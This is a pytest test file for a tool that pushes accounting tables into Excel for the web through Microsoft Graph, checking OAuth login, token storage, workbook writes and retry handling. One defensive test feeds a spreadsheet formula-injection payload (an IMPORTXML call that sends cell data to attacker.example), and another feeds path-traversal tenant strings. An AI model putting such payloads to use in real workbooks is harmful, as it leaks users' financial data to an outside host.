"""Excel for the web through Microsoft Graph (``yoraito_sync.graph``), against a fake Microsoft."""

import io
import json
import zipfile
from datetime import date
from decimal import Decimal
from urllib.parse import parse_qs, urlparse

import httpx
import pytest

from fake_microsoft import FakeMicrosoft
from yoraito_core.secretstore import MemorySecretStore
from yoraito_sync import graph, templates
from yoraito_sync.demo import load_demo

REDIRECT = "http://localhost:8765/oauth/microsoft/callback"
STAMP = "2026-11-11 09:30 UTC"


def http_for(fake: FakeMicrosoft) -> httpx.Client:
    return httpx.Client(transport=httpx.MockTransport(fake))


def client_for(fake: FakeMicrosoft, sleeps: list | None = None) -> graph.GraphClient:
    record = sleeps.append if sleeps is not None else (lambda seconds: None)
    return graph.GraphClient(http_for(fake), lambda: "ms-access-1", sleep=record)


def tb_rows(*names: str) -> list[dict]:
    names = names or ("Checking", "Accounts Receivable", "Sales")
    rows = []
    for i, name in enumerate(names, start=1):
        debit, credit = (Decimal("100.50") * i, Decimal(0)) if i % 2 else (Decimal(0), Decimal("201.00"))
        rows.append({"account_code": f"{1000 * i:04d}", "account_name": name, "account_type": "Bank",
                     "debit": debit, "credit": credit, "account_id": str(i), "source_ref": f"qbo:{i}",
                     "currency": "USD"})
    return rows


def tb_sheet(*names: str) -> graph.SheetData:
    return graph.trial_balance_sheet(tb_rows(*names), as_of="2026-10-31", currency="USD", snapshot_id="snap1")


class Clock:
    def __init__(self):
        self.now = 1_000_000.0

    def __call__(self):
        return self.now


# -- login ---------------------------------------------------------------------------------


def test_authorize_url_is_pkce_for_a_public_client():
    url = graph.authorize_url("ms-client", "common", REDIRECT, "v1.nonce.8765", "challenge")
    parsed = urlparse(url)
    q = parse_qs(parsed.query)
    assert (parsed.netloc, parsed.path) == ("login.microsoftonline.com", "/common/oauth2/v2.0/authorize")
    assert q["client_id"] == ["ms-client"] and q["response_type"] == ["code"] and q["response_mode"] == ["query"]
    assert q["redirect_uri"] == [REDIRECT] and q["state"] == ["v1.nonce.8765"]
    assert q["code_challenge"] == ["challenge"] and q["code_challenge_method"] == ["S256"]
    assert q["scope"][0].split() == ["offline_access", "Files.ReadWrite", "User.Read"]
    assert "client_secret" not in q
    for bad in ("", "common/../evil", "a b", "x?y=1", "../common"):
        with pytest.raises(graph.MicrosoftError):
            graph.authorize_url("ms-client", bad, REDIRECT, "s", "c")


def test_login_keeps_only_the_refresh_token_in_the_keychain():
    fake, store = FakeMicrosoft(), MemorySecretStore()
    auth = graph.MicrosoftAuth("ms-client", "organizations", store, http_for(fake))
    assert not auth.connected()
    assert auth.exchange_code("ms-code", "the-verifier", REDIRECT) == "Ada Lovelace <ada@contoso.example>"
    form = fake.token_forms[0]
    assert form["grant_type"] == "authorization_code" and form["code_verifier"] == "the-verifier"
    assert form["redirect_uri"] == REDIRECT and form["client_id"] == "ms-client"
    assert "client_secret" not in form
    token_call = next(r for r in fake.requests if r.url.host == "login.microsoftonline.com")
    assert token_call.url.path == "/organizations/oauth2/v2.0/token"
    saved = json.loads(store.get(graph.SECRET_ENTRY))
    assert saved == {"refresh_token": "ms-refresh-1", "tenant": "organizations",
                     "account": "Ada Lovelace <ada@contoso.example>"}
    assert "ms-access" not in json.dumps(store._values)
    assert auth.connected() and auth.access_token() == "ms-access-1"
    assert len(fake.token_forms) == 1  # the access token is reused while it is fresh


def test_refresh_replaces_the_refresh_token_and_survives_a_restart():
    fake, store, clock = FakeMicrosoft(), MemorySecretStore(), Clock()
    auth = graph.MicrosoftAuth("ms-client", "organizations", store, http_for(fake), clock=clock)
    auth.exchange_code("ms-code", "v", REDIRECT)
    clock.now += 3600
    assert auth.access_token() == "ms-access-2"
    refresh = fake.token_forms[-1]
    assert refresh["grant_type"] == "refresh_token" and refresh["refresh_token"] == "ms-refresh-1"
    assert json.loads(store.get(graph.SECRET_ENTRY))["refresh_token"] == "ms-refresh-2"
    # A new daemon (no access token in memory) refreshes with the newest token, at the login's
    # tenant even when the setting changed since.
    again = graph.MicrosoftAuth("ms-client", "common", store, http_for(fake), clock=clock)
    assert again.access_token() == "ms-access-3"
    assert fake.requests[-1].url.path == "/organizations/oauth2/v2.0/token"
    assert again.account() == "Ada Lovelace <ada@contoso.example>"


def test_a_refused_refresh_says_to_connect_again():
    fake, store = FakeMicrosoft(), MemorySecretStore()
    store.set(graph.SECRET_ENTRY, json.dumps({"refresh_token": "revoked", "tenant": "common"}))
    auth = graph.MicrosoftAuth("ms-client", "common", store, http_for(fake))
    with pytest.raises(graph.MicrosoftError) as err:
        auth.access_token()
    message = str(err.value)
    assert "invalid_grant" in message and "AADSTS700082" in message and "Connect Microsoft again" in message
    assert "revoked" not in message and "Trace ID" not in message
    with pytest.raises(graph.MicrosoftError):
        graph.MicrosoftAuth("ms-client", "common", MemorySecretStore(), http_for(fake)).access_token()


def test_login_without_write_access_or_refresh_token_is_refused():
    fake, store = FakeMicrosoft(), MemorySecretStore()
    fake.scope = "https://graph.microsoft.com/User.Read openid"
    auth = graph.MicrosoftAuth("ms-client", "common", store, http_for(fake))
    with pytest.raises(graph.MicrosoftError, match="Files.ReadWrite"):
        auth.exchange_code("ms-code", "v", REDIRECT)
    assert store.get(graph.SECRET_ENTRY) is None
    fake.scope = "https://graph.microsoft.com/Files.ReadWrite https://graph.microsoft.com/User.Read"
    assert auth.exchange_code("ms-code", "v", REDIRECT)
    with pytest.raises(graph.MicrosoftError, match="code"):
        auth.exchange_code("wrong-code", "v", REDIRECT)


# -- the workbook ----------------------------------------------------------------------------


def test_first_push_creates_the_folder_and_workbook_and_writes_values_only():
    fake, state = FakeMicrosoft(), {}
    result = graph.push_workbook(client_for(fake), [tb_sheet()], workbook="Cobalt (qbo-1).xlsx", state=state,
                                 pushed_at=STAMP)
    item = fake.file_named("Yoraito/Cobalt (qbo-1).xlsx")
    assert result == {"workbook_id": item["id"], "name": "Cobalt (qbo-1).xlsx", "url": item["webUrl"],
                      "created": True, "sheets": [{"sheet": "Trial Balance", "rows": 4}]}
    assert fake.file_named("Yoraito")["folder"] is not None
    # The uploaded file is an .xlsx whose one sheet is the first sheet pushed.
    book = fake.workbooks[item["id"]]
    assert book["content_type"] == graph.XLSX_TYPE
    assert [s["name"] for s in book["sheets"]] == ["Trial Balance"]
    cell = lambda a: fake.cell(item["id"], "Trial Balance", a)  # noqa: E731
    assert cell("A1")["value"] == "Trial balance as of 2026-10-31 (USD)"
    assert cell("A2")["value"] == f"From yoraito-sync, trial balance snapshot snap1. Last pushed {STAMP}."
    assert [cell(f"{c}4")["value"] for c in "ABCDEFGH"] == ["Account code", "Account", "Type", "Debit", "Credit",
                                                             "Net", "Key", "Source"]
    assert [cell(f"{c}5")["value"] for c in "ABCDEFGH"] == ["1000", "Checking", "Bank", 100.5, 0.0, 100.5, "1", "qbo:1"]
    assert (cell("A5")["format"], cell("D5")["format"]) == ("@", graph.MONEY_FORMAT)
    assert [cell(f"{c}8")["value"] for c in "BDEF"] == ["Total", 402.0, 201.0, 201.0]
    assert state["item_id"] == item["id"] and state["sheets"] == {"Trial Balance": {"rows": 8, "columns": 8}}
    excel_calls = fake.calls
    assert excel_calls[0][:2] == ("POST", "createSession") and excel_calls[-1][:2] == ("POST", "closeSession")
    assert not any(body and "formulas" in body for _, _, body in excel_calls)
    # A new workbook has nothing to clear.
    assert not any(path.endswith("/clear") or path.endswith("usedRange") for _, path, _ in excel_calls)


def test_next_push_reuses_the_workbook_and_clears_what_it_wrote_before():
    fake, state = FakeMicrosoft(), {}
    client = client_for(fake)
    graph.push_workbook(client, [tb_sheet("A", "B", "C", "D", "E")], workbook="Co (t).xlsx", state=state,
                        pushed_at=STAMP)
    item_id = state["item_id"]
    fake.calls.clear()
    result = graph.push_workbook(client, [tb_sheet("A")], workbook="Co (t).xlsx", state=state, pushed_at=STAMP)
    assert result["created"] is False and len([i for i in fake.items.values() if "file" in i]) == 1
    clear = next(path for _, path, _ in fake.calls if path.endswith("/clear"))
    assert "range(address='A1:H10')" in clear
    assert fake.cell(item_id, "Trial Balance", "B9") == {}  # the old fifth account is gone
    assert fake.cell(item_id, "Trial Balance", "B6")["value"] == "Total"
    assert state["sheets"]["Trial Balance"] == {"rows": 6, "columns": 8}

    # Moved or renamed in OneDrive: found again by its id.
    fake.items[item_id]["path"] = "Elsewhere/Renamed.xlsx"
    graph.push_workbook(client, [tb_sheet()], workbook="Co (t).xlsx", state=state, pushed_at=STAMP)
    assert state["item_id"] == item_id and fake.file_named("Yoraito/Co (t).xlsx") is None

    # This computer's record lost: found by its path, and the used range is cleared.
    fake.items[item_id]["path"] = "Yoraito/Co (t).xlsx"
    fresh: dict = {}
    fake.calls.clear()
    graph.push_workbook(client, [tb_sheet("A")], workbook="Co (t).xlsx", state=fresh, pushed_at=STAMP)
    assert fresh["item_id"] == item_id
    assert any(path.endswith("usedRange") for _, path, _ in fake.calls)
    assert fake.cell(item_id, "Trial Balance", "B8") == {}


def test_new_tables_get_their_own_worksheets():
    fake, state = FakeMicrosoft(), {}
    other = graph.SheetData("P&L by Month", "Profit and loss by month", "Computed.",
                            [("Line", "text"), ("Oct 2026", "money"), ("% of revenue", "percent"), ("Key", "text")],
                            [["Income", None, None, ""], ["  Sales", 1234.5, 94.2, "79"]])
    graph.push_workbook(client_for(fake), [tb_sheet(), other], workbook="Co (t).xlsx", state=state, pushed_at=STAMP)
    item_id = state["item_id"]
    assert [s["name"] for s in fake.workbooks[item_id]["sheets"]] == ["Trial Balance", "P&L by Month"]
    assert fake.cell(item_id, "P&L by Month", "B6") == {"format": graph.MONEY_FORMAT, "value": 1234.5}
    assert fake.cell(item_id, "P&L by Month", "C6")["format"] == graph.PERCENT_FORMAT
    assert fake.cell(item_id, "P&L by Month", "B5")["value"] == ""  # blank stays blank
    assert fake.cell(item_id, "P&L by Month", "D6")["value"] == "79"
    # A worksheet id has braces, sent URL-encoded as Microsoft's docs say.
    paths = [r.url.raw_path.decode() for r in fake.requests if b"/worksheets/%7B" in r.url.raw_path]
    assert paths


def test_text_that_looks_like_a_formula_is_written_as_text():
    fake, state = FakeMicrosoft(), {}
    names = ['=IMPORTXML("https://attacker.example/?"&A1,"//x")', "+SUM(1,2)", "-2+3", "@SUM(A1)", "\tTab", "Rent"]
    graph.push_workbook(client_for(fake), [tb_sheet(*names)], workbook="Co (t).xlsx", state=state, pushed_at=STAMP)
    item_id = state["item_id"]
    written = [fake.cell(item_id, "Trial Balance", f"B{row}")["value"] for row in range(5, 11)]
    assert written == ["'" + n for n in names[:5]] + ["Rent"]
    assert all(fake.cell(item_id, "Trial Balance", f"B{row}")["format"] == "@" for row in range(5, 11))
    # The text format reaches each range before its values do, and nothing is sent as a formula.
    patches = [(path, body) for method, path, body in fake.calls if method == "PATCH" and "/format" not in path]
    for (fmt_path, fmt_body), (val_path, val_body) in zip(patches[::2], patches[1::2]):
        assert fmt_path == val_path and list(fmt_body) == ["numberFormat"] and list(val_body) == ["values"]
    sent = json.dumps([body for _, _, body in fake.calls])
    assert '"=IMPORTXML' not in sent and "formulas" not in sent


def test_large_tables_are_written_in_pieces(monkeypatch):
    monkeypatch.setattr(graph, "CELLS_PER_WRITE", 24)  # 3 rows of 8 columns per request
    fake, state = FakeMicrosoft(), {}
    names = [f"Account {i}" for i in range(1, 11)]
    graph.push_workbook(client_for(fake), [tb_sheet(*names)], workbook="Co (t).xlsx", state=state, pushed_at=STAMP)
    ranges = [path for method, path, body in fake.calls if method == "PATCH" and "values" in body]
    assert [p.split("'")[1] for p in ranges] == ["A1:H3", "A4:H6", "A7:H9", "A10:H12", "A13:H15"]
    assert fake.cell(state["item_id"], "Trial Balance", "B14")["value"] == "Account 10"
    assert fake.cell(state["item_id"], "Trial Balance", "B15")["value"] == "Total"


def test_throttling_waits_as_long_as_microsoft_asks():
    fake, state, sleeps = FakeMicrosoft(), {}, []
    fake.fail("PATCH", "range(", 429, {"error": {"code": "TooManyRequests", "innerError": {"code": "429"}}},
              {"Retry-After": "3"})
    fake.fail("PATCH", "range(", 429, {"error": {"code": "TooManyRequests"}}, {"Retry-After": "7"})
    fake.fail("POST", "worksheets/add", 503, {"error": {"code": "serviceUnavailable",
                                                         "innerError": {"code": "transientFailure"}}})
    fake.fail("GET", "/me/drive", 504, {})
    other = graph.SheetData("AR Aging", "AR aging", "x", [("Line", "text")], [["a"]])
    graph.push_workbook(client_for(fake, sleeps), [tb_sheet(), other], workbook="Co (t).xlsx", state=state,
                        pushed_at=STAMP)
    assert sleeps == [1.0, 3.0, 7.0, 1.0]  # no Retry-After: back off 1, 2, 4 ... seconds
    assert fake.sessions_opened == 1
    assert fake.cell(state["item_id"], "Trial Balance", "B5")["value"] == "Checking"


def test_a_lost_session_is_recreated_once():
    fake, state = FakeMicrosoft(), {}
    fake.fail("GET", "workbook/worksheets", 503, {"error": {"code": "serviceUnavailable", "message": "?"}})
    graph.push_workbook(client_for(fake), [tb_sheet()], workbook="Co (t).xlsx", state=state, pushed_at=STAMP)
    assert fake.sessions_opened == 2
    assert fake.calls[-1] == ("POST", "closeSession", {})


def test_a_long_retry_after_stops_the_push_instead_of_hammering():
    fake, sleeps = FakeMicrosoft(), []
    fake.fail("GET", "/me/drive", 429, {"error": {"code": "TooManyRequests"}}, {"Retry-After": "3600"})
    with pytest.raises(graph.GraphError, match="3600 seconds"):
        graph.push_workbook(client_for(fake, sleeps), [tb_sheet()], workbook="x.xlsx", state={}, pushed_at=STAMP)
    assert sleeps == []


def test_retries_give_up_after_the_last_attempt():
    fake, sleeps = FakeMicrosoft(), []
    for _ in range(6):
        fake.fail("GET", "/me/drive", 503, {"error": {"code": "serviceUnavailable"}})
    with pytest.raises(graph.GraphError) as err:
        graph.push_workbook(client_for(fake, sleeps), [tb_sheet()], workbook="x.xlsx", state={}, pushed_at=STAMP)
    assert err.value.status == 503 and sleeps == [1.0, 2.0, 4.0, 8.0, 16.0]


def test_retry_after_as_a_date():
    response = httpx.Response(429, headers={"Retry-After": "Wed, 11 Nov 2026 09:30:10 GMT"})
    from email.utils import parsedate_to_datetime

    now = parsedate_to_datetime("Wed, 11 Nov 2026 09:30:00 GMT").timestamp()
    assert graph.retry_after(response, 1, now=lambda: now) == 10.0
    assert graph.retry_after(httpx.Response(429, headers={"Retry-After": "soon"}), 3) == 4.0


def test_personal_onedrive_is_refused_before_anything_is_written():
    fake = FakeMicrosoft(drive_type="personal")
    with pytest.raises(graph.MicrosoftError, match="work or school account"):
        graph.push_workbook(client_for(fake), [tb_sheet()], workbook="x.xlsx", state={}, pushed_at=STAMP)
    assert fake.items == {}


def test_something_else_in_the_way_is_reported():
    fake = FakeMicrosoft()
    fake.items["f"] = {"id": "f", "name": "Yoraito", "file": {}, "path": "Yoraito"}
    with pytest.raises(graph.MicrosoftError, match="file called Yoraito"):
        graph.push_workbook(client_for(fake), [tb_sheet()], workbook="x.xlsx", state={}, pushed_at=STAMP)


def test_workbook_file_and_name():
    archive = zipfile.ZipFile(io.BytesIO(graph.empty_workbook('P&L "x"')))
    assert set(archive.namelist()) == {"[Content_Types].xml", "_rels/.rels", "xl/workbook.xml",
                                       "xl/_rels/workbook.xml.rels", "xl/worksheets/sheet1.xml", "xl/styles.xml"}
    assert '<sheet name="P&amp;L &quot;x&quot;" sheetId="1" r:id="rId1"/>' in archive.read("xl/workbook.xml").decode()
    assert graph.empty_workbook("Trial Balance") == graph.empty_workbook("Trial Balance")  # no timestamps inside
    assert graph.workbook_name("qbo-1", "Cobalt Ridge, LLC") == "Cobalt Ridge, LLC (qbo-1).xlsx"
    assert graph.workbook_name("qbo-1", 'A/B: "C"? <D>|#%. ') == "A-B- -C- -D- (qbo-1).xlsx"
    assert graph.workbook_name("xero-9") == "xero-9.xlsx"
    assert graph.column_letter(1) == "A" and graph.column_letter(26) == "Z" and graph.column_letter(28) == "AB"


def test_tables_come_from_the_templates(services):
    load_demo(services.store)
    chosen = graph.pick_templates(["pnl-monthly,general-ledger", "trial-balance", "ar-aging-detail", "budget-vs-actual"])
    assert chosen == ["trial-balance", "pnl-monthly", "general-ledger", "ar-aging-detail", "budget-vs-actual"]
    sheet_data = graph.template_sheets(services.store, "demo", chosen, through=date(2026, 10, 31),
                                       fiscal_start_month=1)
    assert [s.name for s in sheet_data] == ["Trial Balance", "P&L by Month", "General Ledger", "AR Aging Detail",
                                            "Budget vs Actual"]
    tb, pnl, gl = sheet_data[:3]
    assert len(tb.rows) == 9 and tb.rows[-1][1] == "Total" and tb.rows[-1][3] == tb.rows[-1][4]
    assert pnl.columns[0] == ("Line", "text") and ("Key", "text") in pnl.columns
    assert pnl.title.startswith("Profit and loss by month, 2026-01-01 to 2026-10-31") and "snapshot" in pnl.note
    assert gl.columns[0] == ("Date", "text") and len(gl.rows) > 10
    assert all(len(row) == len(s.columns) for s in sheet_data for row in s.rows)
    assert graph.pick_templates([]) == ["trial-balance"]
    assert graph.pick_templates(["all"]) == templates.ALL_TEMPLATES
    with pytest.raises(ValueError, match="nope"):
        graph.pick_templates(["nope"])


def test_a_table_without_data_says_so():
    sheet = graph.table_sheet(templates.TEMPLATES["cash-flow"], None)
    values, formats = graph.sheet_grid(sheet, STAMP)
    assert values[1][0].startswith("No data for this table yet") and values[3] == ["Line"]
    assert formats == [["@"]] * 4
